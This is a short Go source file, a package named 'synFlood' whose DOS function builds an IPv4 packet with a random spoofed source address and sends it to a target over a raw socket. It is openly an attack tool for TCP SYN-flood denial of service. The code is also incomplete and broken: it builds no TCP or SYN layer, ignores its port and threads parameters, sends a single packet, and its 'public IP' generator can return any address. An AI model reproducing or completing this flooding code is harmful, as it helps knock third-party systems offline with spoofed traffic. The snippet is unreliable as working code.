package synFlood

import (
	"fmt"
	"math/rand"
	"net"
	"os"

	"github.com/google/gopacket"
	"github.com/google/gopacket/layers"
)

func DOS(target string, port int, threads int) {
	// create raw packet

	ip := &layers.IPv4{
		SrcIP: net.ParseIP(generateRandomIP()),
		DstIP: net.ParseIP(target),
	}

	buf := gopacket.NewSerializeBuffer()
	opts := gopacket.SerializeOptions{} // See SerializeOptions for more details.
	err := ip.SerializeTo(buf, opts)
	if err != nil {
		fmt.Println(err)
		os.Exit(1)
	}

	// create raw socket
	conn, err := net.Dial("ip4:tcp", target)
	if err != nil {
		fmt.Println(err)
		os.Exit(1)
	}

	// send packet
	_, err = conn.Write(buf.Bytes())
	if err != nil {
		fmt.Println(err)
		os.Exit(1)
	}

	// close connection
	err = conn.Close()

}

// generate a random public IP address
func generateRandomIP() string {
	var ip string
	for i := 0; i < 4; i++ {
		ip += fmt.Sprintf("%d.", rand.Intn(255))
	}
	return ip[:len(ip)-1]
}
